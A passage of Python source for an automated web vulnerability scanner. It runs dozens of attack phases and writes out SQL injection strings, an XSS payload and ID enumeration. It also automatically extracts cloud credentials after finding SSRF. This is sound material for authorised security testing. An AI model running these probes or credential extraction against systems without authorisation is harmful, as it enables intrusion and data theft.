                if val["type"] in ("API Key", "Internal URL"):
                    knowledge.add_finding(
                        f"Hardcoded {val['type']} in JavaScript", "high",
                        f"Found in: {val['source']}",
                        f"{val['type']}: {val['value']}",
                        val["value"],
                        "Remove hardcoded secrets from client-side JavaScript. Use environment variables server-side.",
                    )

            total_routes = js_recon_data.get("total_routes", 0)
            cb("js_recon_done", f"{total_routes} routes, {len(js_recon_data.get('source_maps', []))} source maps, {len(js_recon_data.get('hardcoded_values', []))} secrets")
        except BaseException as e:
            cb("js_recon_done", f"JS recon: {e}")

        # ═══════════════════════════════════════════════
        # Phase 3: PROBE FOR VULNS
        # ═══════════════════════════════════════════════
        # Read scanning toggles from config
        scanning_cfg = scan_config.get("scanning", {})

        async def safe_probe(label, coro, timeout=60):
            try:
                await asyncio.wait_for(coro, timeout=timeout)
            except asyncio.TimeoutError:
                cb(f"{label}_done", f"timed out after {timeout}s")
                return
            except BaseException as e:
                cb(f"{label}_done", f"skipped: {type(e).__name__}: {str(e)[:80]}")
                return
            cb(f"{label}_done", f"done")

        if scanning_cfg.get("xss", True):
            cb("xss", "Testing XSS...")
            await safe_probe("xss", probe_xss(knowledge, client))
        if scanning_cfg.get("sqli", True):
            cb("sqli", "Testing SQL injection...")
            await safe_probe("sqli", probe_sqli(knowledge, client))
        if scanning_cfg.get("open_redirect", True):
            cb("redirect", "Testing open redirects...")
            await safe_probe("redirect", probe_open_redirect(knowledge, client))
        if scanning_cfg.get("ssrf", True):
            cb("ssrf", "Testing SSRF...")
            await safe_probe("ssrf", probe_ssrf(knowledge, client))
        if scanning_cfg.get("cors", True):
            cb("cors", "Testing CORS...")
            await safe_probe("cors", probe_cors(knowledge, client))
        cb("csrf", "Testing CSRF...")
        await safe_probe("csrf", probe_csrf(knowledge, client))
        cb("lfi", "Testing path traversal...")
        await safe_probe("lfi", probe_path_traversal(knowledge, client))
        cb("probe_done", f"{len(knowledge.findings)} findings so far")

        # ═══════════════════════════════════════════════
        # Phase 3b: CONTEXT-AWARE XSS (sniper mode)
        # ═══════════════════════════════════════════════
        try:
            from modules.context_xss import context_aware_xss
            cb("context_xss", "Context-aware XSS (detecting reflection context, picking sniper payloads)...")
            ctx_results = await asyncio.wait_for(context_aware_xss(domain, knowledge.parameters, knowledge.forms), timeout=60)
            for f in ctx_results.get("findings", []):
                knowledge.add_finding(f["type"], f["severity"], f["location"], f["evidence"], f.get("payload", ""), f.get("remediation", ""))
            knowledge.attempts += ctx_results.get("tested", 0)
            cb("context_xss_done", f"{len(ctx_results.get('findings', []))} context XSS, {ctx_results.get('reflections_found', 0)} reflection points")
        except BaseException as e:
            cb("context_xss_done", f"Context XSS: {e}")

        # ═══════════════════════════════════════════════
        # Phase 3c: TIME-BASED BLIND SQLi
        # ═══════════════════════════════════════════════
        try:
            from modules.time_sqli import hunt_time_sqli
            cb("time_sqli", "Time-based blind SQLi (measuring response delays)...")
            time_results = await asyncio.wait_for(hunt_time_sqli(domain, knowledge.parameters, knowledge.forms, knowledge.technologies), timeout=90)
            for f in time_results.get("findings", []):
                knowledge.add_finding(f["type"], f["severity"], f["location"], f["evidence"], f.get("payload", ""), f.get("remediation", ""))
            knowledge.attempts += time_results.get("tested", 0)
            cb("time_sqli_done", f"{len(time_results.get('findings', []))} time-based SQLi findings")
        except BaseException as e:
            cb("time_sqli_done", f"Time SQLi: {e}")

        # ═══════════════════════════════════════════════
        # Phase 3d: IDOR HUNTING
        # ═══════════════════════════════════════════════
        try:
            from modules.idor_hunter import hunt_idors
            cb("idor", "Hunting IDOR (testing every ID parameter for object reference flaws)...")
            idor_results = await asyncio.wait_for(hunt_idors(domain, knowledge.parameters, knowledge.endpoints), timeout=60)
            for f in idor_results.get("findings", []):
                knowledge.add_finding(f["type"], f["severity"], f["location"], f["evidence"], f.get("payload", ""), f.get("remediation", ""))
            knowledge.attempts += idor_results.get("tested", 0)
            cb("idor_done", f"{len(idor_results.get('findings', []))} IDOR findings from {idor_results.get('candidates', 0)} candidates")
        except BaseException as e:
            cb("idor_done", f"IDOR: {e}")

        # ═══════════════════════════════════════════════
        # Phase 3e: RESPONSE DIFFING (advanced anomaly detection)
        # ═══════════════════════════════════════════════
        try:
            from modules.response_diff import diff_scan
            cb("diff", "Response diffing (catching subtle anomalies)...")
            diff_results = await asyncio.wait_for(diff_scan(domain, knowledge.endpoints, knowledge.parameters), timeout=60)
            knowledge.attempts += diff_results.get("total_tested", 0)

            for anomaly in diff_results.get("anomalies", []):
                sig = anomaly.get("significance", "")
                if sig == "critical" or anomaly.get("payload_name") == "BOOLEAN_SQLI_DETECTED":
                    knowledge.add_finding(
                        "Blind SQLi via Response Diffing",
                        "critical", anomaly["url"],
                        anomaly.get("note", f"Response anomaly: {anomaly['diffs']}"),
                        anomaly["payload_value"],
                        f"Use parameterized queries on '{anomaly['param']}'.",
                    )
                elif sig == "high":
                    knowledge.add_finding(
                        f"Response Anomaly ({anomaly['payload_name']})",
                        "medium", anomaly["url"],
                        f"Param '{anomaly['param']}' causes significant response change. Diffs: {anomaly['diffs']}",
                        anomaly["payload_value"],
                        f"Investigate the '{anomaly['param']}' parameter for injection vulnerabilities.",
                    )
            cb("diff_done", f"{len(diff_results.get('anomalies', []))} anomalies from {diff_results.get('total_tested', 0)} diffs")
        except BaseException as e:
            cb("diff_done", f"Response diff: {e}")

        # ═══════════════════════════════════════════════
        # Phase 3f: API/SPA PROBING (JSON response scanning)
        # ═══════════════════════════════════════════════
        try:
            cb("api_probe", "Probing API endpoints (JSON XSS, SQLi in error messages, IDOR)...")
            api_findings = 0
            api_sem = asyncio.Semaphore(MAX_CONCURRENT)

            # Common REST API patterns to discover
            api_discovery_paths = [
                "/api/Products", "/api/Users", "/api/Feedbacks", "/api/Complaints",
                "/api/Baskets", "/api/Cards", "/api/Deliverys", "/api/Memorys",
                "/api/Quantitys", "/api/Recycles", "/api/SecurityQuestions",
                "/rest/products/search?q=test", "/rest/user/login",
                "/api/v1/users", "/api/v1/products", "/api/v1/orders",
            ]

            async def probe_api_sqli(api_url, param_name, method="GET"):
                nonlocal api_findings
                async with api_sem:
                    sqli_payloads_api = ["'", "' OR 1=1--", "'; DROP TABLE--", "1' UNION SELECT null--", "\\"]
                    for payload in sqli_payloads_api:
                        try:
                            if method == "GET" and "?" in api_url:
                                base, qs = api_url.split("?", 1)
                                test_url = f"{base}?{param_name}={urllib.parse.quote(payload)}"
                            else:
                                test_url = f"{api_url}?{param_name}={urllib.parse.quote(payload)}"

                            resp = await client.get(test_url, timeout=REQUEST_TIMEOUT, follow_redirects=True)
                            knowledge.attempts += 1
                            body = resp.content.decode('utf-8', errors='replace').lower()

                            # Check for SQL errors in JSON responses
                            sql_json_patterns = [
                                "sql", "sqlite", "mysql", "postgres", "syntax error",
                                "unclosed quotation", "unterminated string",
                                "sequelizedatabaseerror", "sqliteerror",
                                "near \"'\"", "unrecognized token",
                            ]
                            for pat in sql_json_patterns:
                                if pat in body:
                                    knowledge.add_finding(
                                        "SQL Injection (API Error Leak)",
                                        "critical",
                                        test_url,
                                        f"API returns SQL error in JSON response: pattern '{pat}' found",
                                        payload,
                                        f"Use parameterized queries. Never expose SQL errors in API responses.",
                                    )
                                    api_findings += 1
                                    return True
                        except Exception:
                            pass
                return False

            async def probe_api_xss(api_url, param_name):
                nonlocal api_findings
                async with api_sem:
                    xss_canary = "<script>alert(1)</script>"
                    try:
                        test_url = f"{api_url}?{param_name}={urllib.parse.quote(xss_canary)}"
                        resp = await client.get(test_url, timeout=REQUEST_TIMEOUT, follow_redirects=True)
                        knowledge.attempts += 1

                        # If the payload is reflected in JSON unescaped, that's XSS
                        if xss_canary in resp.content.decode('utf-8', errors='replace'):
                            ct = resp.headers.get("content-type", "")
                            if "json" in ct:
                                knowledge.add_finding(
                                    "Reflected XSS in JSON API",
                                    "high",
                                    test_url,
                                    f"XSS payload reflected unescaped in JSON response. If rendered by frontend without sanitization, XSS is possible.",
                                    xss_canary,
                                    f"Escape all user input in API responses. Frontend must sanitize before DOM insertion.",
                                )
                                api_findings += 1
                                return True
                    except Exception:
                        pass
                return False

            async def probe_api_idor(base_url_str):
                nonlocal api_findings
                async with api_sem:
                    # Try sequential IDs
                    for endpoint_suffix in ["/1", "/2", "/3"]:
                        try:
                            resp = await client.get(
                                f"{base_url_str}{endpoint_suffix}",
                                timeout=REQUEST_TIMEOUT, follow_redirects=True,
                            )
                            knowledge.attempts += 1
                            if resp.status_code == 200 and len(resp.content.decode('utf-8', errors='replace')) > 20:
                                try:
                                    data = json.loads(resp.content.decode('utf-8', errors='replace'))
                                    if data and "data" in data or isinstance(data, dict) and len(data) > 1:
                                        knowledge.add_finding(
                                            "IDOR (API Object Access)",
                                            "high",
                                            f"{base_url_str}{endpoint_suffix}",
                                            f"API returns data for object ID {endpoint_suffix[1:]} without authentication. Attacker can enumerate all objects.",
                                            f"GET {base_url_str}{endpoint_suffix}",
                                            "Implement authorization checks. Verify user owns the requested object.",
                                        )
                                        api_findings += 1
                                        return True
                                except json.JSONDecodeError:
                                    pass
                        except Exception:
                            pass
                return False

            # Discover API endpoints
            base = knowledge.base_url
            tasks = []
            for path in api_discovery_paths:
                full = f"{base}{path}"
                if full not in knowledge.api_endpoints:
                    knowledge.api_endpoints.append(full)

            # Test each API endpoint
            for api_url in knowledge.api_endpoints[:20]:
                # Extract param from URL if present
                if "?" in api_url:
                    _, qs = api_url.split("?", 1)
                    for pair in qs.split("&"):
                        if "=" in pair:
                            param_name = pair.split("=")[0]
                            tasks.append(probe_api_sqli(api_url, param_name))
                            tasks.append(probe_api_xss(api_url, param_name))
                else:
                    # Try IDOR on REST endpoints
                    tasks.append(probe_api_idor(api_url))
                    # Also test with common param names
                    for p in ["q", "id", "search", "query", "name"]:
                        tasks.append(probe_api_sqli(api_url, p))

            if tasks:
                await asyncio.gather(*tasks)

            cb("api_probe_done", f"{api_findings} API vulnerabilities from {len(knowledge.api_endpoints)} endpoints")
        except BaseException as e:
            cb("api_probe_done", f"API probe: {e}")

        # ═══════════════════════════════════════════════
        # Phase 4: DEEP SCAN
        # ═══════════════════════════════════════════════
        cb("js", "Analyzing JS files for secrets...")
        await safe_probe("js", scan_js_files(knowledge, client), timeout=60)
        cb("info", "Checking info disclosure paths...")
        await safe_probe("info", scan_info_disclosure(knowledge, client), timeout=60)
        cb("rate", "Testing rate limiting...")
        await safe_probe("rate", probe_rate_limiting(knowledge, client), timeout=30)
        cb("deep_done", f"{len(knowledge.findings)} total findings")

        # ═══════════════════════════════════════════════
        # Phase 4b: AUTH SCANNER (missing auth on endpoints)
        # ═══════════════════════════════════════════════
        try:
            from modules.auth_scanner import scan_authenticated as scan_auth
            cb("auth", "Scanning for missing authentication on endpoints...")
            auth_results = await asyncio.wait_for(scan_auth(domain, knowledge.endpoints, knowledge.api_endpoints), timeout=60)
            for f in auth_results.get("findings", []):
                knowledge.add_finding(f["type"], f["severity"], f["location"], f["evidence"], f.get("payload", ""), f.get("remediation", ""))
            knowledge.attempts += auth_results.get("tested", 0)
            cb("auth_done", f"{len(auth_results.get('findings', []))} auth findings")
        except BaseException as e:
            cb("auth_done", f"Auth scan: {e}")

        # ═══════════════════════════════════════════════
        # Phase 4c: DIRECTORY BRUTEFORCE
        # ═══════════════════════════════════════════════
        try:
            from modules.dir_bruteforce import bruteforce_dirs as dir_brute
            cb("dirbrute", "Directory bruteforce (hidden paths, admin panels, backups)...")
            dir_results = await dir_brute(domain)
            for f in dir_results.get("findings", []):
                knowledge.add_finding(f["type"], f["severity"], f["location"], f["evidence"], f.get("payload", ""), f.get("remediation", ""))
            knowledge.attempts += dir_results.get("tested", 0)
            cb("dirbrute_done", f"{len(dir_results.get('findings', []))} hidden paths found")
        except BaseException as e:
            cb("dirbrute_done", f"Dir brute: {e}")

        # ═══════════════════════════════════════════════
        # Phase 4d: SUBDOMAIN TAKEOVER CHECK
        # ═══════════════════════════════════════════════
        try:
            from modules.subdomain_takeover import scan_takeover
            cb("takeover", "Checking for subdomain takeover vulnerabilities...")
            sem = asyncio.Semaphore(10)
            takeover_results = await asyncio.wait_for(scan_takeover([domain]), timeout=60)
            for f in takeover_results.get("findings", []):
                knowledge.add_finding(f["type"], f["severity"], f["location"], f["evidence"], f.get("payload", ""), f.get("remediation", ""))
            knowledge.attempts += takeover_results.get("tested", 0)
            cb("takeover_done", f"{len(takeover_results.get('findings', []))} takeover candidates")
        except BaseException as e:
            cb("takeover_done", f"Takeover: {e}")

        # ═══════════════════════════════════════════════
        # Phase 4e: HEADER INJECTION
        # ═══════════════════════════════════════════════
        try:
            from modules.header_injection import scan_header_injection as test_headers
            cb("headers", "Testing header injection (Host, X-Forwarded-For, CRLF)...")
            header_results = await test_headers(domain, knowledge.endpoints[:15])
            for f in header_results.get("findings", []):
                knowledge.add_finding(f["type"], f["severity"], f["location"], f["evidence"], f.get("payload", ""), f.get("remediation", ""))
            knowledge.attempts += header_results.get("tested", 0)
            cb("headers_done", f"{len(header_results.get('findings', []))} header injection findings")
        except BaseException as e:
            cb("headers_done", f"Headers: {e}")

        # ═══════════════════════════════════════════════
        # Phase 4f: FUZZER
        # ═══════════════════════════════════════════════
        try:
            from modules.fuzzer import fuzz_params as fuzz_endpoints
            cb("fuzz", "Fuzzing parameters with edge-case payloads...")
            fuzz_results = await fuzz_endpoints(domain, knowledge.parameters[:15])
            for f in fuzz_results.get("findings", []):
                knowledge.add_finding(f["type"], f["severity"], f["location"], f["evidence"], f.get("payload", ""), f.get("remediation", ""))
            knowledge.attempts += fuzz_results.get("tested", 0)
            cb("fuzz_done", f"{len(fuzz_results.get('findings', []))} fuzz findings")
        except BaseException as e:
            cb("fuzz_done", f"Fuzz: {e}")

        # ═══════════════════════════════════════════════
        # Phase 5: ADVANCED ATTACKS
        # ═══════════════════════════════════════════════
        cb("advanced", "Running advanced attacks (session, logic, race, smuggling, cache)...")
        try:
            from modules.advanced_attacks import run_advanced_attacks
            knowledge_data = {
                "endpoints": knowledge.endpoints,
                "forms": knowledge.forms,
            }
            adv_results = await asyncio.wait_for(run_advanced_attacks(domain, knowledge_data), timeout=120)
            for f in adv_results.get("findings", []):
                knowledge.add_finding(f["type"], f["severity"], f["location"], f["evidence"], f.get("payload", ""), f.get("remediation", ""))
            knowledge.attempts += adv_results.get("total_tested", 0)
            cb("advanced_done", f"{adv_results['total_findings']} advanced findings")
        except BaseException as e:
            cb("advanced_done", f"Advanced attacks: {e}")

        # ═══════════════════════════════════════════════
        # Phase 5b: JWT ATTACKS
        # ═══════════════════════════════════════════════
        try:
            from modules.jwt_attack import hunt_jwt_vulns
            cb("jwt", "Hunting JWT vulnerabilities (crack, forge, escalate)...")
            jwt_results = await asyncio.wait_for(hunt_jwt_vulns(domain, knowledge.endpoints), timeout=60)
            for f in jwt_results.get("findings", []):
                knowledge.add_finding(f["type"], f["severity"], f["location"], f["evidence"], f.get("payload", ""), f.get("remediation", ""))
            knowledge.attempts += jwt_results.get("tested", 0)
            cb("jwt_done", f"{jwt_results.get('jwts_found', 0)} JWTs found, {len(jwt_results.get('findings', []))} vulnerabilities")
        except BaseException as e:
            cb("jwt_done", f"JWT: {e}")

        # ═══════════════════════════════════════════════
        # Phase 5c: NoSQL INJECTION
        # ═══════════════════════════════════════════════
        try:
            from modules.nosql_injection import hunt_nosql
            cb("nosql", "Testing NoSQL injection (MongoDB operators, auth bypass)...")
            nosql_results = await asyncio.wait_for(hunt_nosql(domain, knowledge.forms, knowledge.parameters), timeout=60)
            for f in nosql_results.get("findings", []):
                knowledge.add_finding(f["type"], f["severity"], f["location"], f["evidence"], f.get("payload", ""), f.get("remediation", ""))
            knowledge.attempts += nosql_results.get("tested", 0)
            cb("nosql_done", f"{len(nosql_results.get('findings', []))} NoSQL injection findings")
        except BaseException as e:
            cb("nosql_done", f"NoSQL: {e}")

        # ═══════════════════════════════════════════════
        # Phase 5d: GRAPHQL INTROSPECTION & ATTACK
        # ═══════════════════════════════════════════════
        try:
            from modules.graphql_introspect import hunt_graphql
            cb("graphql", "Hunting GraphQL endpoints (introspection, IDOR, mutations)...")
            gql_results = await asyncio.wait_for(hunt_graphql(domain), timeout=60)
            for f in gql_results.get("findings", []):
                knowledge.add_finding(f["type"], f["severity"], f["location"], f["evidence"], f.get("payload", ""), f.get("remediation", ""))
            knowledge.attempts += gql_results.get("tested", 0)
            endpoint = gql_results.get("endpoint", "None")
            cb("graphql_done", f"Endpoint: {endpoint or 'None'}, {len(gql_results.get('findings', []))} findings")
        except BaseException as e:
            cb("graphql_done", f"GraphQL: {e}")

        # ═══════════════════════════════════════════════
        # Phase 5e: FILE UPLOAD ATTACKS
        # ═══════════════════════════════════════════════
        try:
            from modules.upload_attack import hunt_uploads
            cb("upload", "Testing file upload vulnerabilities (extension bypass, web shells)...")
            upload_results = await asyncio.wait_for(hunt_uploads(domain, knowledge.endpoints, knowledge.forms), timeout=60)
            for f in upload_results.get("findings", []):
                knowledge.add_finding(f["type"], f["severity"], f["location"], f["evidence"], f.get("payload", ""), f.get("remediation", ""))
            knowledge.attempts += upload_results.get("tested", 0)
            cb("upload_done", f"{upload_results.get('upload_endpoints', 0)} upload endpoints, {len(upload_results.get('findings', []))} findings")
        except BaseException as e:
            cb("upload_done", f"Upload: {e}")

        # ═══════════════════════════════════════════════
        # Phase 5f0: DOM XSS (browser-based)
        # ═══════════════════════════════════════════════
        try:
            from modules.dom_xss import hunt_dom_xss
            cb("dom_xss", "DOM XSS scanning (headless browser, JS execution)...")
            dom_results = await asyncio.wait_for(hunt_dom_xss(domain, knowledge.endpoints, knowledge.parameters), timeout=90)
            for f in dom_results.get("findings", []):
                knowledge.add_finding(f["type"], f["severity"], f["location"], f["evidence"], f.get("payload", ""), f.get("remediation", ""))
            knowledge.attempts += dom_results.get("tested", 0)
            sources = len(dom_results.get("sources_found", []))
            sinks = len(dom_results.get("sinks_found", []))
            cb("dom_xss_done", f"{len(dom_results.get('findings', []))} DOM XSS findings, {sources} sources, {sinks} sinks")
        except BaseException as e:
            cb("dom_xss_done", f"DOM XSS: {e}")

        # ═══════════════════════════════════════════════
        # Phase 5f: XXE (XML External Entity)
        # ═══════════════════════════════════════════════
        try:
            from modules.xxe_attack import hunt_xxe
            cb("xxe", "Testing XXE (file read, SSRF, DoS via XML parsers)...")
            xxe_results = await asyncio.wait_for(hunt_xxe(domain, knowledge.endpoints, knowledge.forms), timeout=60)
            for f in xxe_results.get("findings", []):
                knowledge.add_finding(f["type"], f["severity"], f["location"], f["evidence"], f.get("payload", ""), f.get("remediation", ""))
            knowledge.attempts += xxe_results.get("tested", 0)
            cb("xxe_done", f"{len(xxe_results.get('findings', []))} XXE findings")
        except BaseException as e:
            cb("xxe_done", f"XXE: {e}")

        # ═══════════════════════════════════════════════
        # Phase 5g: SSRF (Server-Side Request Forgery)
        # ═══════════════════════════════════════════════
        try:
            from modules.ssrf_attack import hunt_ssrf
            cb("ssrf", "Testing SSRF (cloud metadata, internal services, bypasses)...")
            ssrf_results = await asyncio.wait_for(hunt_ssrf(domain, knowledge.parameters, knowledge.endpoints, callback_url), timeout=60)
            for f in ssrf_results.get("findings", []):
                knowledge.add_finding(f["type"], f["severity"], f["location"], f["evidence"], f.get("payload", ""), f.get("remediation", ""))
            knowledge.attempts += ssrf_results.get("tested", 0)
            cb("ssrf_done", f"{len(ssrf_results.get('findings', []))} SSRF findings")
            
            # ═══════════════════════════════════════════════
            # Phase 5g-CLOUD: Auto Cloud Exploitation (if SSRF found & mode allows)
            # ═══════════════════════════════════════════════
            if mode in ["deep", "cloud"] and ssrf_results.get("findings"):
                try:
                    from modules.cloud_infra_scanner import hunt_cloud_from_ssrf
                    cb("cloud_infra", "SSRF detected! Launching cloud infrastructure exploitation...")
                    cloud_results = await asyncio.wait_for(
                        hunt_cloud_from_ssrf(
                            domain=domain,
                            ssrf_findings=ssrf_results.get("findings", []),
                            validate_creds=True
                        ),
                        timeout=120
                    )
                    for f in cloud_results.findings:
                        knowledge.add_finding(
                            vuln_type=f.title,
                            severity=f.severity,
                            location=f.location,
                            evidence=f.evidence,
                            payload=f.location,
                            remediation=f.remediation
                        )
                    if cloud_results.valid_credentials:
                        cb("cloud_creds", f"CRITICAL: {len(cloud_results.valid_credentials)} valid cloud credentials extracted!")
                    cb("cloud_infra_done", f"{len(cloud_results.findings)} cloud findings")
                except Exception as e:
                    cb("cloud_infra_done", f"Cloud exploit: {e}")
        except BaseException as e:
            cb("ssrf_done", f"SSRF: {e}")

        # ═══════════════════════════════════════════════
        # Phase 5h: PROTOTYPE POLLUTION
        # ═══════════════════════════════════════════════
        try:
            from modules.prototype_pollution import hunt_prototype_pollution
            cb("pp", "Testing prototype pollution (JS object poisoning, privilege escalation)...")
            pp_results = await asyncio.wait_for(hunt_prototype_pollution(domain, knowledge.endpoints, knowledge.forms), timeout=60)
            for f in pp_results.get("findings", []):
                knowledge.add_finding(f["type"], f["severity"], f["location"], f["evidence"], f.get("payload", ""), f.get("remediation", ""))
            knowledge.attempts += pp_results.get("tested", 0)
            cb("pp_done", f"{len(pp_results.get('findings', []))} prototype pollution findings")
        except BaseException as e:
            cb("pp_done", f"Prototype Pollution: {e}")

        # ═══════════════════════════════════════════════
        # Phase 5i: RACE CONDITIONS
        # ═══════════════════════════════════════════════
        try:
            from modules.race_condition import hunt_race_conditions
            cb("race", "Testing race conditions (50 concurrent requests on state-changing endpoints)...")
            race_results = await asyncio.wait_for(hunt_race_conditions(domain, knowledge.endpoints, knowledge.forms), timeout=90)
            for f in race_results.get("findings", []):
                knowledge.add_finding(f["type"], f["severity"], f["location"], f["evidence"], f.get("payload", ""), f.get("remediation", ""))
            knowledge.attempts += race_results.get("tested", 0)
            cb("race_done", f"{len(race_results.get('findings', []))} race condition findings, {race_results.get('endpoints_found', 0)} race-prone endpoints")
        except BaseException as e:
            cb("race_done", f"Race: {e}")

        # ═══════════════════════════════════════════════
        # Phase 5j: SSTI ALL ENGINES
        # ═══════════════════════════════════════════════
        try:
            from modules.ssti_scanner import hunt_ssti
            cb("ssti", "Testing SSTI all engines (Jinja2, Twig, Freemarker, Velocity, Mako, ERB, Handlebars)...")
            ssti_results = await asyncio.wait_for(hunt_ssti(domain, knowledge.parameters, knowledge.forms, knowledge.technologies), timeout=60)
            for f in ssti_results.get("findings", []):
                knowledge.add_finding(f["type"], f["severity"], f["location"], f["evidence"], f.get("payload", ""), f.get("remediation", ""))
            knowledge.attempts += ssti_results.get("tested", 0)
            cb("ssti_done", f"{len(ssti_results.get('findings', []))} SSTI findings")
        except BaseException as e:
            cb("ssti_done", f"SSTI: {e}")

        # ═══════════════════════════════════════════════
        # Phase 5k: PAYMENT & WORKFLOW LOGIC
        # ═══════════════════════════════════════════════
        try:
            from modules.payment_logic import hunt_payment_logic
            cb("payment", "Testing payment manipulation, coupon abuse, workflow bypass...")
            payment_results = await asyncio.wait_for(hunt_payment_logic(domain, knowledge.endpoints, knowledge.forms), timeout=60)
            for f in payment_results.get("findings", []):
                knowledge.add_finding(f["type"], f["severity"], f["location"], f["evidence"], f.get("payload", ""), f.get("remediation", ""))
            knowledge.attempts += payment_results.get("tested", 0)
            cb("payment_done", f"{len(payment_results.get('findings', []))} payment/logic findings")
        except BaseException as e:
            cb("payment_done", f"Payment: {e}")

        # ═══════════════════════════════════════════════
        # Phase 5l: DESERIALIZATION ATTACKS
        # ═══════════════════════════════════════════════
        try:
            from modules.deserialization import hunt_deserialization
            cb("deser", "Testing deserialization (Java, PHP, .NET ViewState)...")
            deser_results = await asyncio.wait_for(hunt_deserialization(domain, knowledge.endpoints, knowledge.parameters, knowledge.technologies), timeout=60)
            for f in deser_results.get("findings", []):
                knowledge.add_finding(f["type"], f["severity"], f["location"], f["evidence"], f.get("payload", ""), f.get("remediation", ""))
            knowledge.attempts += deser_results.get("tested", 0)
            cb("deser_done", f"{len(deser_results.get('findings', []))} deserialization findings")
        except BaseException as e:
            cb("deser_done", f"Deser: {e}")

        # ═══════════════════════════════════════════════
        # Phase 5m: EXTRA ATTACKS (LDAP, Log4Shell, Clickjacking, ImageMagick)
        # ═══════════════════════════════════════════════
        try:
            from modules.extra_attacks import hunt_all_extras
            cb("extras", "Testing LDAP injection, Log4Shell, clickjacking, ImageMagick RCE...")
            extra_results = await asyncio.wait_for(hunt_all_extras(domain, knowledge.endpoints, knowledge.parameters, knowledge.forms), timeout=60)
            for f in extra_results.get("findings", []):
                knowledge.add_finding(f["type"], f["severity"], f["location"], f["evidence"], f.get("payload", ""), f.get("remediation", ""))
            knowledge.attempts += extra_results.get("tested", 0)
            cb("extras_done", f"{len(extra_results.get('findings', []))} extra findings")
        except BaseException as e:
            cb("extras_done", f"Extras: {e}")

        # ═══════════════════════════════════════════════
        # Phase 5n: OAUTH / AUTH FLOW ATTACKS
        # ═══════════════════════════════════════════════
        try:
            from modules.oauth_attack import hunt_auth_flaws
            cb("oauth", "Testing OAuth, password reset, 2FA bypass...")
            oauth_results = await asyncio.wait_for(hunt_auth_flaws(domain, knowledge.endpoints, knowledge.forms), timeout=60)
            for f in oauth_results.get("findings", []):
                knowledge.add_finding(f["type"], f["severity"], f["location"], f["evidence"], f.get("payload", ""), f.get("remediation", ""))
            knowledge.attempts += oauth_results.get("tested", 0)
            cb("oauth_done", f"{len(oauth_results.get('findings', []))} auth flow findings")
        except BaseException as e:
            cb("oauth_done", f"OAuth: {e}")

        # ═══════════════════════════════════════════════
        # Phase 6: BLIND PAYLOADS (if callback URL provided)
        # ═══════════════════════════════════════════════
        blind_data = {}
        if callback_url:
            try:
                from modules.blind_xss import inject_blind_payloads
                cb("blind", f"Injecting blind payloads (callback: {callback_url})...")
                params_for_blind = [{"url": p["url"], "param": p["param"]} for p in knowledge.parameters[:20]]
                blind_data = await inject_blind_payloads(domain, callback_url, knowledge.endpoints, params_for_blind)
                injected = blind_data.get("total_injected", 0)
                cb("blind_done", f"{injected} blind payloads injected. Monitor {callback_url} for callbacks.")
                knowledge.add_insight(f"Blind XSS/SSRF: {injected} payloads injected. Check {callback_url} for delayed triggers.")
            except BaseException as e:
                cb("blind_done", f"Blind payloads: {e}")
        else:
            cb("blind_skip", "Skipped blind payloads (no callback URL). Use --callback-url to enable.")

        # ═══════════════════════════════════════════════
        # Phase 7: CHAIN ENGINE v2 (11 rules)
        # ═══════════════════════════════════════════════
        cb("chain", "Running chain engine v2 (11 attack chains)...")
        chain_count = 0
        try:
            from modules.chain_engine import evaluate_chains

            # Build passive recon context for the chain engine
            passive_context = {
                "technology": {
                    "security_headers": {},
                    "cookies": [],
                    "cdn": "",
                },
            }
            # Check for missing security headers
            for header in ["content-security-policy", "x-frame-options", "x-content-type-options", "strict-transport-security"]:
                if header not in [h.lower() for h in knowledge.interesting_headers.keys()]:
                    passive_context["technology"]["security_headers"][header] = "MISSING"

            chains = evaluate_chains(knowledge.findings, passive_context)
            for chain in chains:
                # Don't duplicate the basic XSS+CSP chain we already do inline
                if chain.get("chain_id") == "xss_no_csp":
                    continue
                knowledge.add_finding(
                    chain["type"], chain["severity"], chain["location"],
                    chain["evidence"] + (f"\n\nATTACK SCENARIO:\n{chain['attack_scenario']}" if chain.get("attack_scenario") else ""),
                    chain.get("payload", ""),
                    chain.get("remediation", "Fix the individual vulnerabilities."),
                )
                chain_count += 1
            cb("chain_done", f"{chain_count} attack chains discovered")
        except BaseException as e:
            cb("chain_done", f"Chain engine: {e}")
            # Fallback to inline chaining
            await chain_findings(knowledge, client)

        # Log all findings to request logger
        for f in knowledge.findings:
            req_logger.log("FINDING", f.get("location", ""), 0, finding=f.get("type", ""), note=f.get("evidence", "")[:200])

        cb("complete", f"Hunt complete: {knowledge.attempts} requests, {len(knowledge.findings)} findings")

    finally:
        # Clean up the client
        try:
            await _raw_client.aclose()
        except Exception:
            pass

    # ═══════════════════════════════════════════════
    # Phase 8: EXPLOIT GENERATION
    # ═══════════════════════════════════════════════
    exploits = []
    try:
        from modules.exploit_gen import generate_all_exploits
        exploits = generate_all_exploits(knowledge.findings, domain)
    except Exception as e:
        logger.debug(f"Exploit gen: {e}")

    # ═══════════════════════════════════════════════
    # Phase 8b: NUCLEI SCAN (11,997 community templates)
    # ═══════════════════════════════════════════════
    try:
        from modules.nuclei_scan import run_nuclei, get_nuclei_path
        if get_nuclei_path() and profile != "quick":
            cb("nuclei", "Running Nuclei (12,957 templates in phases -- CVEs by year, exposures, misconfigs, panels, takeovers, ssl)...")
            # Quick scan uses fewer phases and higher rate limit
            _nuclei_severity = "critical,high" if profile == "aggressive" else "critical,high,medium"
            _nuclei_rate     = 100 if profile == "aggressive" else 30
            _nuclei_timeout  = 15 if profile == "aggressive" else 30
            nuclei_results = await run_nuclei(domain, severity=_nuclei_severity, rate_limit=_nuclei_rate, timeout_mins=_nuclei_timeout)
            for f in nuclei_results.get("findings", []):
                knowledge.add_finding(f["type"], f["severity"], f["location"], f["evidence"], f.get("payload", ""), f.get("remediation", ""))
            knowledge.attempts += len(nuclei_results.get("findings", []))
            phases_done = nuclei_results.get("phases_completed", 0)
            phases_total = nuclei_results.get("phases_total", 0)
            cb("nuclei_done", f"{len(nuclei_results.get('findings', []))} Nuclei findings | {phases_done}/{phases_total} phases completed")
        else:
            cb("nuclei_done", "Nuclei not installed (optional -- install for 11,997 extra checks)")
    except Exception as e:
        cb("nuclei_done", f"Nuclei: {e}")

    # ═══════════════════════════════════════════════
    # Phase 9a: SAVE TO MEMORY + SCAN HISTORY
    # ═══════════════════════════════════════════════
    try:
        from modules.vuln_memory import remember_scan
        remember_scan(domain, knowledge.findings, knowledge.technologies, knowledge.waf_detected)
        cb("memory", "Scan saved to vulnerability memory DB")
    except Exception as e:
        logger.debug(f"Memory save: {e}")

    try:
        from modules.scan_history import record_scan, diff_scans
